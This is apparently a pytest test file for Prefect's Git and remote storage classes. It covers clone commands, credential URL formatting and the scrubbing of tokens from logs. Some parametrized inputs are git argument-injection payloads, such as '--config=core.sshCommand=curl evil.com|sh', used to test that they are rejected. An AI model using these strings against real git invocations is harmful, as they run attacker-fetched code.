import asyncio
import logging
import os
import re
import shutil
import stat
import subprocess
import sys
import threading
from pathlib import Path
from textwrap import dedent
from typing import Any, Callable, NamedTuple, Optional
from unittest.mock import AsyncMock, MagicMock, call
from urllib.parse import urlparse, urlunparse

import pytest
from pydantic import SecretStr

from prefect.blocks.core import Block, BlockNotSavedError
from prefect.blocks.system import Secret
from prefect.deployments.steps.core import run_step
from prefect.filesystems import LocalFileSystem, ReadableDeploymentStorage
from prefect.runner.storage import (
    BlockStorageAdapter,
    GitRepository,
    LocalStorage,
    RemoteStorage,
    RunnerStorage,
    _clear_read_only_attributes,
    _get_git_clone_error_hint,
    _get_remote_storage_error_hint,
    _rmtree_including_read_only,
    create_storage_from_source,
)
from prefect.utilities.filesystem import tmpchdir

pytestmark = pytest.mark.clear_db


@pytest.fixture(autouse=True)
def tmp_cwd(monkeypatch, tmp_path):
    monkeypatch.chdir(str(tmp_path))


class TestCreateStorageFromSource:
    @pytest.mark.parametrize(
        "url, expected_type",
        [
            ("git://github.com/user/repo.git", "GitRepository"),
            ("https://github.com/user/repo.git", "GitRepository"),
        ],
    )
    def test_create_git_storage(self, url, expected_type):
        storage = create_storage_from_source(url)
        assert isinstance(storage, eval(expected_type))
        assert storage.pull_interval == 60  # default value

    @pytest.mark.parametrize(
        "url, pull_interval",
        [
            ("git://github.com/user/repo.git", 120),
            ("http://github.com/user/repo.git", 30),
        ],
    )
    def test_create_git_storage_custom_pull_interval(self, url, pull_interval):
        storage = create_storage_from_source(url, pull_interval=pull_interval)
        assert isinstance(
            storage, GitRepository
        )  # We already know it's GitRepository from above tests
        assert storage.pull_interval == pull_interval

    @pytest.mark.parametrize(
        "url",
        [
            "s3://my-bucket/path/to/folder",
            "ftp://example.com/path/to/folder",
        ],
    )
    def test_alternative_storage_url(self, url):
        storage = create_storage_from_source(url)
        assert isinstance(storage, RemoteStorage)
        assert storage._url == url
        assert storage.pull_interval == 60  # default value

    @pytest.mark.parametrize(
        "path",
        [
            "/path/to/local/flows",
            "C:\\path\\to\\local\\flows",
            "file:///path/to/local/flows",
            "flows",  # Relative Path
        ],
    )
    def test_local_storage_path(self, path):
        storage = create_storage_from_source(path)

        path = path.split("://")[-1]  # split from Scheme when present

        assert isinstance(storage, LocalStorage)
        assert storage._path == Path(path).resolve()
        assert storage.pull_interval == 60  # default value


@pytest.fixture
def mock_run_process(monkeypatch):
    mock_run_process = AsyncMock()
    result_mock = MagicMock()
    result_mock.stdout = "https://github.com/org/repo.git".encode()
    mock_run_process.return_value = result_mock
    monkeypatch.setattr("prefect.runner.storage.run_process", mock_run_process)
    return mock_run_process


async def _failing_git_clone(cmd: list[str], **kwargs: Any) -> None:
    """Simulate a failed `git clone` whose stderr echoes the credentialed URL.

    Used instead of cloning from GitHub so tests don't depend on the network.
    """
    url = next(arg for arg in cmd if arg.startswith("https://"))
    raise subprocess.CalledProcessError(
        128,
        cmd,
        stderr=(
            f"Cloning into 'repo'...\n"
            f"fatal: unable to access '{url}/': GnuTLS recv error (-110):"
            " The TLS connection was non-properly terminated.\n"
        ).encode(),
    )


class MockCredentials(Block):
    token: Optional[SecretStr] = None
    access_token: Optional[SecretStr] = None
    username: Optional[str] = None
    password: Optional[SecretStr] = None


class MockGitLabCredentials(Block):
    """Mock GitLab credentials block for testing."""

    _block_type_slug = "gitlab-credentials"
    token: Optional[SecretStr] = None

    def format_git_credentials(self, url: str) -> str:
        """
        Format and return the full git URL with GitLab credentials embedded.

        Handles both personal access tokens and deploy tokens correctly:
        - Personal access tokens: prefixed with "oauth2:"
        - Deploy tokens (username:token format): used as-is
        - Already prefixed tokens: not double-prefixed

        Args:
            url: Repository URL (e.g., "https://gitlab.com/org/repo.git")

        Returns:
            Complete URL with credentials embedded

        Raises:
            ValueError: If token is not configured
        """
        if not self.token:
            raise ValueError("Token is required for GitLab authentication")

        token_value = self.token.get_secret_value()

        # Deploy token detection: contains ":" but not "oauth2:" prefix
        # Deploy tokens should not have oauth2: prefix (GitLab 16.3.4+ rejects them)
        # See: https://github.com/PrefectHQ/prefect/issues/10832
        if ":" in token_value and not token_value.startswith("oauth2:"):
            credentials = token_value
        # Personal access token: add oauth2: prefix
        # See: https://github.com/PrefectHQ/prefect/issues/16836
        elif not token_value.startswith("oauth2:"):
            credentials = f"oauth2:{token_value}"
        else:
            # Already prefixed
            credentials = token_value

        # Insert credentials into URL
        parsed = urlparse(url)
        return urlunparse(parsed._replace(netloc=f"{credentials}@{parsed.netloc}"))


class TestGitRepository:
    def test_adheres_to_runner_storage_interface(self):
        assert isinstance(GitRepository, RunnerStorage)

    async def test_init_no_credentials(self, mock_run_process: AsyncMock):
        repo = GitRepository(url="https://github.com/org/repo.git")

        await repo.pull_code()
        # should be no change in url
        mock_run_process.assert_awaited_once_with(
            [
                "git",
                "clone",
                "https://github.com/org/repo.git",
                "--depth",
                "1",
                str(Path.cwd() / "repo"),
            ]
        )

    def test_init_commit_sha_and_branch_raises(self):
        with pytest.raises(
            ValueError,
            match="Cannot provide both a branch and a commit SHA. Please provide only one.",
        ):
            GitRepository(
                url="https://github.com/org/repo.git",
                commit_sha="1234567890",
                branch="main",
            )

    @pytest.mark.parametrize(
        "branch",
        [
            "--upload-pack=touch /tmp/pwned",
            "-u touch /tmp/pwned",
        ],
    )
    def test_init_rejects_option_like_branch(self, branch: str):
        with pytest.raises(ValueError, match="Branch names cannot start with '-'"):
            GitRepository(
                url="https://github.com/org/repo.git",
                branch=branch,
            )

    def test_init_with_username_no_token(self):
        with pytest.raises(
            ValueError,
            match=(
                "If a username is provided, an access token or password must also be"
                " provided."
            ),
        ):
            GitRepository(
                url="https://github.com/org/repo.git",
                credentials={"username": "oauth2"},
            )

    @pytest.mark.parametrize(
        "invalid_sha",
        [
            "--upload-pack=touch /tmp/pwned",
            "--config=core.sshCommand=curl evil.com|sh",
            "-c core.sshCommand=evil",
            "not-a-hex-string",
            "ghijkl",
            "abc",  # too short (< 4 chars)
            "a" * 65,  # too long (exceeds SHA-256 length)
        ],
    )
    def test_init_rejects_invalid_commit_sha(self, invalid_sha: str):
        with pytest.raises(ValueError, match="use the 'branch' parameter instead"):
            GitRepository(
                url="https://github.com/org/repo.git",
                commit_sha=invalid_sha,
            )

    @pytest.mark.parametrize(
        "valid_sha",
        [
            "abcd",  # 4-char short SHA
            "1234567",
            "1234567890",
            "abcdef1234567890abcdef1234567890abcdef12",  # SHA-1 (40 chars)
            "ABCDEF1234567890ABCDEF1234567890ABCDEF12",
            "aAbBcCdD1234567890",
            "a" * 64,  # SHA-256 (64 chars)
        ],
    )
    def test_init_accepts_valid_commit_sha(self, valid_sha: str):
        repo = GitRepository(
            url="https://github.com/org/repo.git",
            commit_sha=valid_sha,
        )
        assert repo._commit_sha == valid_sha

    @pytest.mark.parametrize(
        "suspicious_dir",
        [
            "--config=core.sshCommand=curl http://evil.com|sh",
            "--upload-pack=evil",
        ],
    )
    def test_init_warns_on_directories_starting_with_double_dash(
        self, suspicious_dir: str
    ):
        with pytest.warns(UserWarning, match="starts with '--'"):
            repo = GitRepository(
                url="https://github.com/org/repo.git",
                directories=[suspicious_dir],
            )
        assert repo._directories == [suspicious_dir]

    def test_init_accepts_valid_directories(self):
        repo = GitRepository(
            url="https://github.com/org/repo.git",
            directories=["src", "tests", "-flag-like-dir", "path/to/dir"],
        )
        assert repo._directories == ["src", "tests", "-flag-like-dir", "path/to/dir"]

    def test_init_with_name(self):
        repo = GitRepository(url="https://github.com/org/repo.git", name="custom-name")
        assert repo._name == "custom-name"

    def test_init_default_name_keeps_dots_in_repo_name(self):
        repo = GitRepository(url="https://github.com/org/org.github.io.git")
        assert repo._name == "org.github.io"
        assert repo.destination.name == "org.github.io"

    def test_init_default_name_without_git_suffix_keeps_dots(self):
        repo = GitRepository(url="https://github.com/org/my.github.io")
        assert repo._name == "my.github.io"

    def test_init_with_slashed_branch_name(self):
        """Test that branch names with forward slashes are correctly sanitized in the destination path."""
        repo = GitRepository(
            url="https://github.com/org/repo.git", branch="feature/test-branch"
        )
        assert repo._name == "repo-feature-test-branch"

    def test_destination_property(self, monkeypatch):
        monkeypatch.chdir("/tmp")
        repo = GitRepository(url="https://github.com/org/repo.git", name="custom-name")
        repo.set_base_path(Path("/new/path"))
        assert repo.destination == Path("/new/path/custom-name")

    def test_pull_interval_property(self):
        repo = GitRepository(url="https://github.com/org/repo.git")
        assert repo.pull_interval == 60

    async def test_pull_code_existing_repo_different_url(self, monkeypatch):
        async def mock_run_process(*args, **kwargs):
            class Result:
                stdout = "https://github.com/org/different-repo.git".encode()

            return Result()

        monkeypatch.setattr("prefect.runner.storage.run_process", mock_run_process)
        monkeypatch.setattr("pathlib.Path.exists", lambda x: ".git" in str(x))

        repo = GitRepository(url="https://github.com/org/repo.git")
        with pytest.raises(
            ValueError,
            match=(
                "The existing repository at .* does not match the configured repository"
            ),
        ):
            await repo.pull_code()

    async def test_pull_code_existing_repo_with_embedded_credentials(self, monkeypatch):
        """
        Regression test for https://github.com/PrefectHQ/prefect/pull/20330

        When a URL with embedded credentials is passed directly (without a
        separate credentials object), pulling from an existing repo should
        still work. The git config stores the URL with credentials, which
        must be compared correctly to the configured URL.
        """

        # Git config returns URL with credentials (as stored during clone)
        async def mock_run_process(*args, **kwargs):
            class Result:
                stdout = (
                    "https://x-access-token:ghp_secret@github.com/org/repo.git".encode()
                )

            return Result()

        monkeypatch.setattr("prefect.runner.storage.run_process", mock_run_process)
        monkeypatch.setattr("pathlib.Path.exists", lambda x: ".git" in str(x))

        # URL passed with embedded credentials (no separate credentials object)
        repo = GitRepository(
            url="https://x-access-token:ghp_secret@github.com/org/repo.git"
        )

        # Should NOT raise - the URLs match (same repo, same credentials)
        # Before fix: raises ValueError because stripped URL != URL with creds
        await repo.pull_code()

    async def test_pull_code_clears_readonly_before_pull(
        self, monkeypatch: pytest.MonkeyPatch
    ):
        """Regression test for GitHub issue #22446.

        On Windows, git object files are read-only, so a `git pull` that needs
        to repack or replace them fails with `[WinError 5] Access is denied`.
        The read-only attribute on the `.git` directory must be cleared before
        pulling.
        """

        async def mock_run_process(*args, **kwargs):
            class Result:
                stdout = "https://github.com/org/repo.git".encode()

            return Result()

        monkeypatch.setattr("prefect.runner.storage.run_process", mock_run_process)
        monkeypatch.setattr("pathlib.Path.exists", lambda x: ".git" in str(x))

        clear_mock = MagicMock()
        monkeypatch.setattr(
            "prefect.runner.storage._clear_read_only_attributes", clear_mock
        )

        repo = GitRepository(url="https://github.com/org/repo.git")
        await repo.pull_code()

        clear_mock.assert_called_once_with(repo.destination / ".git")

    async def test_pull_code_clone_repo(self, mock_run_process: AsyncMock, monkeypatch):
        monkeypatch.setattr("pathlib.Path.exists", lambda x: False)

        repo = GitRepository(
            url="https://github.com/org/repo.git",
            credentials={"username": "oauth2", "access_token": "token"},
        )
        await repo.pull_code()

        mock_run_process.assert_awaited_once_with(
            [
                "git",
                "clone",
                "https://oauth2:token@github.com/org/repo.git",
                "--depth",
                "1",
                str(Path.cwd() / "repo"),
            ]
        )

    async def test_clone_repo_sparse(self, mock_run_process: AsyncMock, monkeypatch):
        """
        Check if cloned repo can achieve sparse checkout with an access token
        """
        monkeypatch.setattr("pathlib.Path.exists", lambda x: False)

        repo = GitRepository(
            url="https://github.com/org/repo.git",
            credentials={"username": "oauth2", "access_token": "token"},
            directories=["dir_1", "dir_2"],
        )
        await repo.pull_code()

        expected_calls = [
            call(
                [
                    "git",
                    "clone",
                    "https://oauth2:token@github.com/org/repo.git",
                    "--sparse",
                    "--depth",
                    "1",
                    str(Path.cwd() / "repo"),
                ]
            ),
            call(
                ["git", "sparse-checkout", "set", "--", "dir_1", "dir_2"],
                cwd=Path.cwd() / "repo",
            ),
        ]

        mock_run_process.assert_has_awaits(expected_calls)
        assert mock_run_process.await_args_list == expected_calls, (
            f"Unexpected calls: {mock_run_process.await_args_list}"
        )

    async def test_clone_existing_repo_sparse(
        self, mock_run_process: AsyncMock, monkeypatch
    ):
        # pretend the repo already exists
        monkeypatch.setattr("pathlib.Path.exists", lambda x: ".git" in str(x))

        repo = GitRepository(
            url="https://github.com/org/repo.git",
            credentials={"username": "oauth2", "access_token": "token"},
            directories=["dir_1", "dir_2"],
        )

        await repo.pull_code()

        expected_calls = [
            call(
                ["git", "config", "--get", "remote.origin.url"],
                cwd=str(Path.cwd() / "repo"),
            ),
            call(
                ["git", "config", "--get", "core.sparseCheckout"],
                cwd=Path.cwd() / "repo",
            ),
            call(
                ["git", "sparse-checkout", "set", "--", "dir_1", "dir_2"],
                cwd=Path.cwd() / "repo",
            ),
            call(["git", "fetch", "origin", "--depth", "1"], cwd=Path.cwd() / "repo"),
            call(["git", "reset", "--keep", "FETCH_HEAD"], cwd=Path.cwd() / "repo"),
        ]

        mock_run_process.assert_has_awaits(expected_calls)
        assert mock_run_process.await_args_list == expected_calls, (
            f"Unexpected calls: {mock_run_process.await_args_list}"
        )

    async def test_pull_code_with_username_and_password(
        self,
        monkeypatch,
        mock_run_process: AsyncMock,
    ):
        """
        We need to handle username+password combo for backwards compatibility with
        previous `git_clone` pull step implementation.

        Regression test for https://github.com/PrefectHQ/prefect/issues/11051
        """
        monkeypatch.setattr("pathlib.Path.exists", lambda x: False)

        repo = GitRepository(
            url="https://github.com/org/repo.git",
            credentials={"username": "username", "password": "password"},
        )
        await repo.pull_code()

        mock_run_process.assert_awaited_once_with(
            [
                "git",
                "clone",
                "https://username:password@github.com/org/repo.git",
                "--depth",
                "1",
                str(Path.cwd() / "repo"),
            ]
        )

    def test_eq(self):
        repo1 = GitRepository(url="https://github.com/org/repo.git")
        repo2 = GitRepository(url="https://github.com/org/repo.git")
        repo3 = GitRepository(url="https://github.com/org/different-repo.git")
        assert repo1 == repo2
        assert repo1 != repo3

    def test_repr(self):
        repo = GitRepository(url="https://github.com/org/repo.git")
        assert (
            repr(repo) == "GitRepository(name='repo'"
            " repository='https://github.com/org/repo.git', branch=None)"
        )

    def test_repr_strips_credentials_from_url(self):
        repo = GitRepository(
            url="https://x-access-token:super-secret@github.com/org/repo.git"
        )
        assert (
            repr(repo) == "GitRepository(name='repo'"
            " repository='https://github.com/org/repo.git', branch=None)"
        )

    async def test_clone_repo_debug_log_strips_credentials_from_url(
        self,
        mock_run_process: AsyncMock,
        monkeypatch: pytest.MonkeyPatch,
        caplog: pytest.LogCaptureFixture,
    ):
        monkeypatch.setattr("pathlib.Path.exists", lambda x: False)

        repo = GitRepository(
            url="https://x-access-token:super-secret@github.com/org/repo.git"
        )
        with caplog.at_level(
            logging.DEBUG, logger="prefect.runner.storage.git-repository.repo"
        ):
            await repo.pull_code()

        messages = [record.getMessage() for record in caplog.records]
        assert "Cloning repository https://github.com/org/repo.git" in messages
        assert not any("super-secret" in message for message in messages)

    async def test_include_submodules_property(
        self, mock_run_process: AsyncMock, monkeypatch
    ):
        repo = GitRepository(
            url="https://github.com/org/repo.git", include_submodules=True
        )
        await repo.pull_code()
        mock_run_process.assert_awaited_with(
            [
                "git",
                "clone",
                "https://github.com/org/repo.git",
                "--recurse-submodules",
                "--depth",
                "1",
                str(Path.cwd() / "repo"),
            ]
        )

        # pretend the repo already exists
        monkeypatch.setattr("pathlib.Path.exists", lambda x: ".git" in str(x))

        await repo.pull_code()
        mock_run_process.assert_has_awaits(
            [
                call(
                    ["git", "fetch", "origin", "--depth", "1"],
                    cwd=Path.cwd() / "repo",
                ),
                call(
                    ["git", "reset", "--keep", "FETCH_HEAD"],
                    cwd=Path.cwd() / "repo",
                ),
                call(
                    ["git", "submodule", "update", "--init", "--recursive"],
                    cwd=Path.cwd() / "repo",
                ),
            ]
        )

    async def test_include_submodules_with_credentials(
        self, mock_run_process: AsyncMock, monkeypatch
    ):
        access_token = Secret(value="token")
        await access_token.save("test-token")

        repo = GitRepository(
            url="https://github.com/org/repo.git",
            include_submodules=True,
            credentials={"access_token": access_token},
        )
        await repo.pull_code()
        mock_run_process.assert_awaited_with(
            [
                "git",
                "-c",
                "url.https://token@github.com.insteadOf=https://github.com",
                "clone",
                "https://token@github.com/org/repo.git",
                "--recurse-submodules",
                "--depth",
                "1",
                str(Path.cwd() / "repo"),
            ]
        )

    async def test_pull_code_with_commit_sha(
        self, mock_run_process: AsyncMock, monkeypatch
    ):
        # pretend the repo already exists
        monkeypatch.setattr("pathlib.Path.exists", lambda x: ".git" in str(x))
        # Mock is_current_commit to return False to trigger fetch
        monkeypatch.setattr(
            GitRepository, "is_current_commit", AsyncMock(return_value=False)
        )
        monkeypatch.setattr(GitRepository, "_has_commit", AsyncMock(return_value=False))
        # Mock is_shallow_clone to return True to test unshallow behavior
        monkeypatch.setattr(
            GitRepository, "is_shallow_clone", AsyncMock(return_value=True)
        )

        repo = GitRepository(
            url="https://github.com/org/repo.git", commit_sha="1234567890"
        )

        await repo.pull_code()

        # Verify the expected git commands were called in order
        expected_calls = [
            call(
                ["git", "config", "--get", "remote.origin.url"],
                cwd=str(Path.cwd() / "repo"),
            ),
            call(
                ["git", "config", "--get", "core.sparseCheckout"],
                cwd=Path.cwd() / "repo",
            ),
            call(
                ["git", "fetch", "origin", "--unshallow", "1234567890"],
                cwd=Path.cwd() / "repo",
            ),
            call(
                ["git", "checkout", "1234567890"],
                cwd=Path.cwd() / "repo",
            ),
        ]

        mock_run_process.assert_has_awaits(expected_calls)
        assert mock_run_process.await_args_list == expected_calls

    async def test_is_current_commit_no_sha_raises(self, mock_run_process: AsyncMock):
        repo = GitRepository(url="https://github.com/org/repo.git")
        with pytest.raises(ValueError, match="No commit SHA provided"):
            await repo.is_current_commit()

    async def test_pull_code_with_commit_sha_when_current_commit(
        self, mock_run_process: AsyncMock, monkeypatch
    ):
        # pretend the repo already exists
        monkeypatch.setattr("pathlib.Path.exists", lambda x: ".git" in str(x))
        # Mock is_current_commit to return True to skip fetch/checkout
        monkeypatch.setattr(
            GitRepository, "is_current_commit", AsyncMock(return_value=True)
        )
        # Mock is_shallow_clone to return False (not relevant for this test)
        monkeypatch.setattr(
            GitRepository, "is_shallow_clone", AsyncMock(return_value=False)
        )

        repo = GitRepository(
            url="https://github.com/org/repo.git", commit_sha="1234567890"
        )

        await repo.pull_code()

        # Should only inspect the checkout since the commit is already checked out
        expected_calls = [
            call(
                ["git", "config", "--get", "remote.origin.url"],
                cwd=str(Path.cwd() / "repo"),
            ),
            call(
                ["git", "config", "--get", "core.sparseCheckout"],
                cwd=Path.cwd() / "repo",
            ),
        ]

        mock_run_process.assert_has_awaits(expected_calls)
        assert mock_run_process.await_args_list == expected_calls

    async def test_git_clone_errors_obscure_access_token(
        self, monkeypatch, capsys, tmp_path: Path
    ):
        monkeypatch.setattr("pathlib.Path.exists", lambda x: False)
        mock_run_process = AsyncMock(side_effect=_failing_git_clone)
        monkeypatch.setattr("prefect.runner.storage.run_process", mock_run_process)

        with tmpchdir(str(tmp_path)):
            with pytest.raises(RuntimeError) as exc:
                # we uppercase the token because this test definition does show up in the exception traceback
                await GitRepository(
                    url="https://github.com/prefecthq/prefect.git",
                    branch="definitely-does-not-exist-123",
                    credentials={"access_token": "super-secret-42".upper()},
                ).pull_code()
            # the credentials must have reached git for this test to be meaningful
            assert "super-secret-42".upper() in str(mock_run_process.await_args)
            assert "super-secret-42".upper() not in str(exc.getrepr())
            console_output = capsys.readouterr()
            assert "super-secret-42".upper() not in console_output.out
            assert "super-secret-42".upper() not in console_output.err

    async def test_git_clone_errors_obscure_basic_auth(
        self,
        monkeypatch: pytest.MonkeyPatch,
        capsys: pytest.CaptureFixture[str],
        tmp_path: Path,
    ):
        monkeypatch.setattr("pathlib.Path.exists", lambda x: False)
        mock_run_process = AsyncMock(side_effect=_failing_git_clone)
        monkeypatch.setattr("prefect.runner.storage.run_process", mock_run_process)

        with tmpchdir(str(tmp_path)):
            with pytest.raises(RuntimeError) as exc:
                # we uppercase the auth because this test definition does show up in the exception traceback
                basic_auth_creds = "user:password".upper()
                await GitRepository(
                    url=f"https://{basic_auth_creds}@github.com/prefecthq/prefect.git",
                    branch="definitely-does-not-exist-123",
                ).pull_code()
            # the credentials must have reached git for this test to be meaningful
            assert "user:password".upper() in str(mock_run_process.await_args)
            assert "user:password".upper() not in str(exc.getrepr()), exc.getrepr()
            console_output = capsys.readouterr()
            assert "user:password".upper() not in console_output.out
            assert "user:password".upper() not in console_output.err

    async def test_submodule_update_errors_obscure_access_token(
        self,
        monkeypatch: pytest.MonkeyPatch,
        capsys: pytest.CaptureFixture[str],
    ):
        # we uppercase the token because this test definition does show up in the exception traceback
        token = "super-secret-42".upper()

        async def mock_run_process(cmd: list[str], **kwargs: Any) -> MagicMock:
            if "submodule" in cmd:
                raise subprocess.CalledProcessError(
                    128,
                    cmd,
                    stderr=f"fatal: unable to access 'https://{token}@github.com/org/sub.git/'".encode(),
                )
            result = MagicMock()
            result.stdout = b"https://github.com/org/repo.git"
            return result

        monkeypatch.setattr("prefect.runner.storage.run_process", mock_run_process)
        monkeypatch.setattr("pathlib.Path.exists", lambda x: ".git" in str(x))
        monkeypatch.setattr(
            GitRepository, "is_current_commit", AsyncMock(return_value=True)
        )

        with pytest.raises(RuntimeError, match="Failed to update submodules") as exc:
            await GitRepository(
                url="https://github.com/org/repo.git",
                commit_sha="1234567890",
                include_submodules=True,
                credentials={"access_token": token},
            ).pull_code()
        assert "unable to access" in str(exc.value)
        assert token not in str(exc.getrepr())
        console_output = capsys.readouterr()
        assert token not in console_output.out
        assert token not in console_output.err

    class TestCredentialFormatting:
        async def test_credential_formatting_maintains_secrets(
            self, mock_run_process: AsyncMock
        ):
            """Regression test for https://github.com/PrefectHQ/prefect/issues/11135"""
            access_token = Secret(value="testtoken")
            await access_token.save("test-token")

            repo = GitRepository(
                url="https://github.com/org/repo.git",
                credentials={"access_token": access_token},
            )

            await repo.pull_code()

            assert repo._credentials == {"access_token": access_token}

        async def test_git_clone_with_credentials_block(
            self, mock_run_process: AsyncMock
        ):
            repo = GitRepository(
                url="https://github.com/org/repo.git",
                credentials=MockCredentials(token="mock-token"),
            )

            await repo.pull_code()

            mock_run_process.assert_awaited_once_with(
                [
                    "git",
                    "clone",
                    "https://mock-token@github.com/org/repo.git",
                    "--depth",
                    "1",
                    str(Path.cwd() / "repo"),
                ]
            )

        async def test_git_clone_with_gitlab_credentials_block_self_hosted(
            self, mock_run_process: AsyncMock
        ):
            """
            Test that GitLabCredentials block works with self-hosted GitLab URLs
            that don't contain 'gitlab' in the hostname.

            Regression test for https://github.com/PrefectHQ/prefect/issues/16836
            """
            credentials = MockGitLabCredentials(token="example-token")

            repo = GitRepository(
                url="https://git.company.com/org/repo.git",
                credentials=credentials,
            )

            await repo.pull_code()

            # Should use oauth2: prefix even though URL doesn't contain "gitlab"
            mock_run_process.assert_awaited_once_with(
                [
                    "git",
                    "clone",
                    "https://oauth2:example-token@git.company.com/org/repo.git",
                    "--depth",
                    "1",
                    str(Path.cwd() / "repo"),
                ],
            )

        async def test_git_clone_with_gitlab_credentials_block_deploy_token(
            self, mock_run_process: AsyncMock
        ):
            """
            Test that GitLabCredentials block with deploy tokens (username:token format)
            does not get oauth2: prefix.

            Deploy tokens in oauth2: format are rejected by GitLab 16.3.4+
            Regression test for https://github.com/PrefectHQ/prefect/issues/10832
            """
            # Deploy token format: username:token
            credentials = MockGitLabCredentials(token="deploy-user:deploy-token-value")

            repo = GitRepository(
                url="https://gitlab.com/org/repo.git",
                credentials=credentials,
            )

            await repo.pull_code()

            # Should NOT add oauth2: prefix for deploy tokens
            mock_run_process.assert_awaited_once_with(
                [
                    "git",
                    "clone",
                    "https://deploy-user:deploy-token-value@gitlab.com/org/repo.git",
                    "--depth",
                    "1",
                    str(Path.cwd() / "repo"),
                ],
            )

        async def test_git_clone_with_gitlab_credentials_block_already_prefixed(
            self, mock_run_process: AsyncMock
        ):
            """
            Test that GitLabCredentials block doesn't double-prefix oauth2:
            """
            credentials = MockGitLabCredentials(token="oauth2:example-token")

            repo = GitRepository(
                url="https://git.company.com/org/repo.git",
                credentials=credentials,
            )

            await repo.pull_code()

            # Should not double-prefix
            mock_run_process.assert_awaited_once_with(
                [
                    "git",
                    "clone",
                    "https://oauth2:example-token@git.company.com/org/repo.git",
                    "--depth",
                    "1",
                    str(Path.cwd() / "repo"),
                ],
            )

        async def test_protocol_block_uses_format_git_credentials_method(
            self, mock_run_process: AsyncMock, monkeypatch
        ):
            """
            Test that blocks implementing GitCredentialsFormatter protocol
            use their format_git_credentials method instead of legacy logic.
            """
            credentials = MockGitLabCredentials(token="test-token")

            # Spy on the format_git_credentials method
            original_method = credentials.format_git_credentials
            call_count = []

            def spy_format(*args, **kwargs):
                call_count.append(1)
                return original_method(*args, **kwargs)

            monkeypatch.setattr(credentials, "format_git_credentials", spy_format)

            repo = GitRepository(
                url="https://example.com/org/repo.git",
                credentials=credentials,
            )

            await repo.pull_code()

            # Verify format_git_credentials was called
            assert len(call_count) == 1

            # Verify the result uses the protocol's formatting (oauth2: prefix)
            mock_run_process.assert_awaited_once_with(
                [
                    "git",
                    "clone",
                    "https://oauth2:test-token@example.com/org/repo.git",
                    "--depth",
                    "1",
                    str(Path.cwd() / "repo"),
                ],
            )

        async def test_dict_credentials_gitlab_gets_oauth2_prefix(
            self, mock_run_process: AsyncMock
        ):
            """
            Test that dict credentials (from YAML block references) get oauth2: prefix
            for GitLab URLs.

            When using YAML like:
                credentials: "{{ prefect.blocks.gitlab-credentials.my-block }}"
            the credentials resolve to a dict, not a Block instance.

            Regression test for https://github.com/PrefectHQ/prefect/issues/19861
            """
            # Dict credentials simulate what resolve_block_document_references returns
            repo = GitRepository(
                url="https://gitlab.com/org/repo.git",
                credentials={"token": "my-gitlab-token"},
            )

            await repo.pull_code()

            mock_run_process.assert_awaited_once_with(
                [
                    "git",
                    "clone",
                    "https://oauth2:my-gitlab-token@gitlab.com/org/repo.git",
                    "--depth",
                    "1",
                    str(Path.cwd() / "repo"),
                ],
            )

        async def test_dict_credentials_bitbucket_gets_x_token_auth_prefix(
            self, mock_run_process: AsyncMock
        ):
            """
            Test that dict credentials (from YAML block references) get x-token-auth:
            prefix for BitBucket Cloud URLs.

            Regression test for https://github.com/PrefectHQ/prefect/issues/19861
            """
            repo = GitRepository(
                url="https://bitbucket.org/org/repo.git",
                credentials={"token": "my-bitbucket-token"},
            )

            await repo.pull_code()

            mock_run_process.assert_awaited_once_with(
                [
                    "git",
                    "clone",
                    "https://x-token-auth:my-bitbucket-token@bitbucket.org/org/repo.git",
                    "--depth",
                    "1",
                    str(Path.cwd() / "repo"),
                ],
            )

        async def test_dict_credentials_github_plain_token(
            self, mock_run_process: AsyncMock
        ):
            """
            Test that dict credentials for GitHub use plain token (no prefix).

            Regression test for https://github.com/PrefectHQ/prefect/issues/19861
            """
            repo = GitRepository(
                url="https://github.com/org/repo.git",
                credentials={"token": "my-github-token"},
            )

            await repo.pull_code()

            mock_run_process.assert_awaited_once_with(
                [
                    "git",
                    "clone",
                    "https://my-github-token@github.com/org/repo.git",
                    "--depth",
                    "1",
                    str(Path.cwd() / "repo"),
                ],
            )

        async def test_dict_credentials_gitlab_deploy_token_no_prefix(
            self, mock_run_process: AsyncMock
        ):
            """
            Test that dict credentials with deploy token format (username:token)
            don't get oauth2: prefix for GitLab.

            Regression test for https://github.com/PrefectHQ/prefect/issues/19861
            """
            repo = GitRepository(
                url="https://gitlab.com/org/repo.git",
                credentials={"token": "deploy-user:deploy-token"},
            )

            await repo.pull_code()

            mock_run_process.assert_awaited_once_with(
                [
                    "git",
                    "clone",
                    "https://deploy-user:deploy-token@gitlab.com/org/repo.git",
                    "--depth",
                    "1",
                    str(Path.cwd() / "repo"),
                ],
            )

        async def test_dict_credentials_url_encodes_special_chars_in_username_and_password(
            self, mock_run_process: AsyncMock
        ):
            """
            Test that dict credentials with special characters in username and
            password are properly URL-encoded when constructing the git clone URL.

            Regression test for https://github.com/PrefectHQ/prefect/issues/21537
            """
            repo = GitRepository(
                url="https://bitbucket.test.com/scm/test/test.git",
                credentials={
                    "username": "user@domain.com",
                    "password": "p@ss!word#123",
                },
            )

            await repo.pull_code()

            mock_run_process.assert_awaited_once_with(
                [
                    "git",
                    "clone",
                    "https://user%40domain.com:p%40ss%21word%23123@bitbucket.test.com/scm/test/test.git",
                    "--depth",
                    "1",
                    str(Path.cwd() / "test"),
                ],
            )

        async def test_dict_credentials_url_encodes_bitbucket_server_token(
            self, mock_run_process: AsyncMock
        ):
            """
            Test that BitBucket Server credentials in username:token format
            are properly URL-encoded.

            Regression test for https://github.com/PrefectHQ/prefect/issues/21537
            """
            repo = GitRepository(
                url="https://bitbucketserver.example.com/scm/project/repo.git",
                credentials={"token": "user@corp.com:token!with#special"},
            )

            await repo.pull_code()

            mock_run_process.assert_awaited_once_with(
                [
                    "git",
                    "clone",
                    "https://user%40corp.com:token%21with%23special@bitbucketserver.example.com/scm/project/repo.git",
                    "--depth",
                    "1",
                    str(Path.cwd() / "repo"),
                ],
            )

        async def test_dict_credentials_url_encodes_github_token(
            self, mock_run_process: AsyncMock
        ):
            """
            Test that GitHub tokens with special characters are URL-encoded.

            Regression test for https://github.com/PrefectHQ/prefect/issues/21537
            """
            repo = GitRepository(
                url="https://github.com/org/repo.git",
                credentials={"token": "ghp_token/with+special=chars"},
            )

            await repo.pull_code()

            mock_run_process.assert_awaited_once_with(
                [
                    "git",
                    "clone",
                    "https://ghp_token%2Fwith%2Bspecial%3Dchars@github.com/org/repo.git",
                    "--depth",
                    "1",
                    str(Path.cwd() / "repo"),
                ],
            )

    class TestToPullStep:
        async def test_to_pull_step_with_block_credentials(self):
            credentials = MockCredentials(username="testuser", access_token="testtoken")
            await credentials.save("test-credentials")

            repo = GitRepository(
                url="https://github.com/org/repo.git", credentials=credentials
            )
